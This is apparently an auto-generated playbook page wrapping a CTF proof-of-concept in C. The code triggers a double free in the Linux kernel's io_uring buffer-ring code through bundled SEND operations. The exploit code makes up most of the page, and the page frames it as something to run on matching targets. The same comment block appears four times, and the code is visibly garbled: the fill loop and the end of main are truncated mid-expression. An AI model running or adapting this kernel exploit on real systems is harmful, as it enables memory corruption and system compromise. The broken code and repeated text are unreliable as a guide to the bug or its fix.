# poc

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-790508A1BF60A659`
> Repository: silentzer0/BlackHat-MEA-Quals-2026-Writeups
> Original path: pwn/bug-where/solution/poc.c
> Source: https://github.com/silentzer0/BlackHat-MEA-Quals-2026-Writeups/blob/5d4a24c41fa92d292ebdf54de5c030b1b0e54f78/pwn/bug-where/solution/poc.c
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

* bug-where PoC: double free of kmsg->vec.iovec via io_ring_buffers_peek().
 *
 * io_ring_buffers_peek() ends with
 *      if (arg->mode & KBUF_MODE_FREE)
 *              kfree(arg->iovs);
 * on the *success* path.  KBUF_MODE_FREE is set by io_send_select_buffer() /
 * io_recv_buf_select() exactly when arg->iovs is the request's own
 * kmsg->vec.iovec, so the array that is handed back to the caller (and stays
 * in kmsg->vec.iovec) has already been freed.  The caller then builds an
 * iov_iter over it and the cleanup path frees it a second time.

## Concept

* bug-where PoC: double free of kmsg->vec.iovec via io_ring_buffers_peek().
 *
 * io_ring_buffers_peek() ends with
 *      if (arg->mode & KBUF_MODE_FREE)
 *              kfree(arg->iovs);
 * on the *success* path.  KBUF_MODE_FREE is set by io_send_select_buffer() /
 * io_recv_buf_select() exactly when arg->iovs is the request's own
 * kmsg->vec.iovec, so the array that is handed back to the caller (and stays
 * in kmsg->vec.iovec) has already been freed.  The caller then builds an
 * iov_iter over it and the cleanup path frees it a second time.

## Objective

Use the documented poc script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- poc
- binary_exploitation

## Phases

### analysis: Review the documented script

* bug-where PoC: double free of kmsg->vec.iovec via io_ring_buffers_peek().
 *
 * io_ring_buffers_peek() ends with
 *      if (arg->mode & KBUF_MODE_FREE)
 *              kfree(arg->iovs);
 * on the *success* path.  KBUF_MODE_FREE is set by io_send_select_buffer() /
 * io_recv_buf_select() exactly when arg->iovs is the request's own
 * kmsg->vec.iovec, so the array that is handed back to the caller (and stays
 * in kmsg->vec.iovec) has already been freed.  The caller then builds an
 * iov_iter over it and the cleanup path frees it a second time.

**Expected:** The script's inputs and assumptions match the target.

### exploitation: poc

Run the documented poc script with challenge-specific values.

```c
/*
 * bug-where PoC: double free of kmsg->vec.iovec via io_ring_buffers_peek().
 *
 * io_ring_buffers_peek() ends with
 *      if (arg->mode & KBUF_MODE_FREE)
 *              kfree(arg->iovs);
 * on the *success* path.  KBUF_MODE_FREE is set by io_send_select_buffer() /
 * io_recv_buf_select() exactly when arg->iovs is the request's own
 * kmsg->vec.iovec, so the array that is handed back to the caller (and stays
 * in kmsg->vec.iovec) has already been freed.  The caller then builds an
 * iov_iter over it and the cleanup path frees it a second time.
 */
#include "iou.h"

#define BGID	0
#define NBUFS	8			/* -> kmalloc(NBUFS * 16) array */
#define BUFSZ	64

static struct io_uring_buf_ring *br;
static char *bufmem;

static int pbuf_ring_register(struct ring *r, unsigned entries)
{
	struct io_uring_buf_reg reg;

	br = mmap(NULL, 4096, PROT_READ|PROT_WRITE,
		  MAP_ANONYMOUS|MAP_PRIVATE, -1, 0);
	if (br == MAP_FAILED) return -1;
	memset(br, 0, 4096);

	memset(&reg, 0, sizeof(reg));
	reg.ring_addr = (unsigned long) br;
	reg.ring_entries = entries;
	reg.bgid = BGID;
	return io_uring_register_(r->fd, IORING_REGISTER_PBUF_RING, &reg, 1);
}

static unsigned pub_tail;

/* publish NBUFS more buffers; bl->head only ever moves forward */
static void pbuf_fill(unsigned entries)
{
	unsigned mask = entries - 1;
	unsigned i;

	for (i = 0; i bufs[(pub_tail + i) & mask];
		b->addr = (unsigned long)(bufmem + i * BUFSZ);
		b->len = BUFSZ;
		b->bid = i;
	}
	pub_tail += NBUFS;
	__atomic_store_n(&br->tail, pub_tail, __ATOMIC_RELEASE);
}

/* one bundled SEND with IOSQE_BUFFER_SELECT */
static void bundle_send(struct ring *r, int sock)
{
	struct io_uring_sqe *sqe = ring_get_sqe(r);

	sqe->opcode = IORING_OP_SEND;
	sqe->fd = sock;
	sqe->addr = 0;
	sqe->len = 0;				/* -> max_len = INT_MAX */
	sqe->flags = IOSQE_BUFFER_SELECT;
	sqe->buf_group = BGID;
	sqe->ioprio = IORING_RECVSEND_BUNDLE;
	sqe->msg_flags = MSG_DONTWAIT;
}

int main(void)
{
	struct ring r;
	struct io_uring_cqe cqe;
	int sv[2];
	int i;

	setvbuf(stdout, NULL, _IONBF, 0);

	if (ring_init(&r, 64)) { perror("io_uring_setup"); return 1; }
	printf("[+] ring fd=%d\n", r.fd);

	bufmem = mmap(NULL, NBUFS * BUFSZ, PROT_READ|PROT_WRITE,
		      MAP_ANONYMOUS|MAP_PRIVATE, -1, 0);
	memset(bufmem, 'A', NBUFS * BUFSZ);

	if (pbuf_ring_register(&r, 16)  0)
			;
	}

	printf("[+] survived; if the kernel is buggy it is now corrupt\n");
	sleep(1);
	return 0;
}
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `silentzer0/BlackHat-MEA-Quals-2026-Writeups`
- Path: `pwn/bug-where/solution/poc.c`
- Commit: `5d4a24c41fa92d292ebdf54de5c030b1b0e54f78`
- URL: https://github.com/silentzer0/BlackHat-MEA-Quals-2026-Writeups/blob/5d4a24c41fa92d292ebdf54de5c030b1b0e54f78/pwn/bug-where/solution/poc.c

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
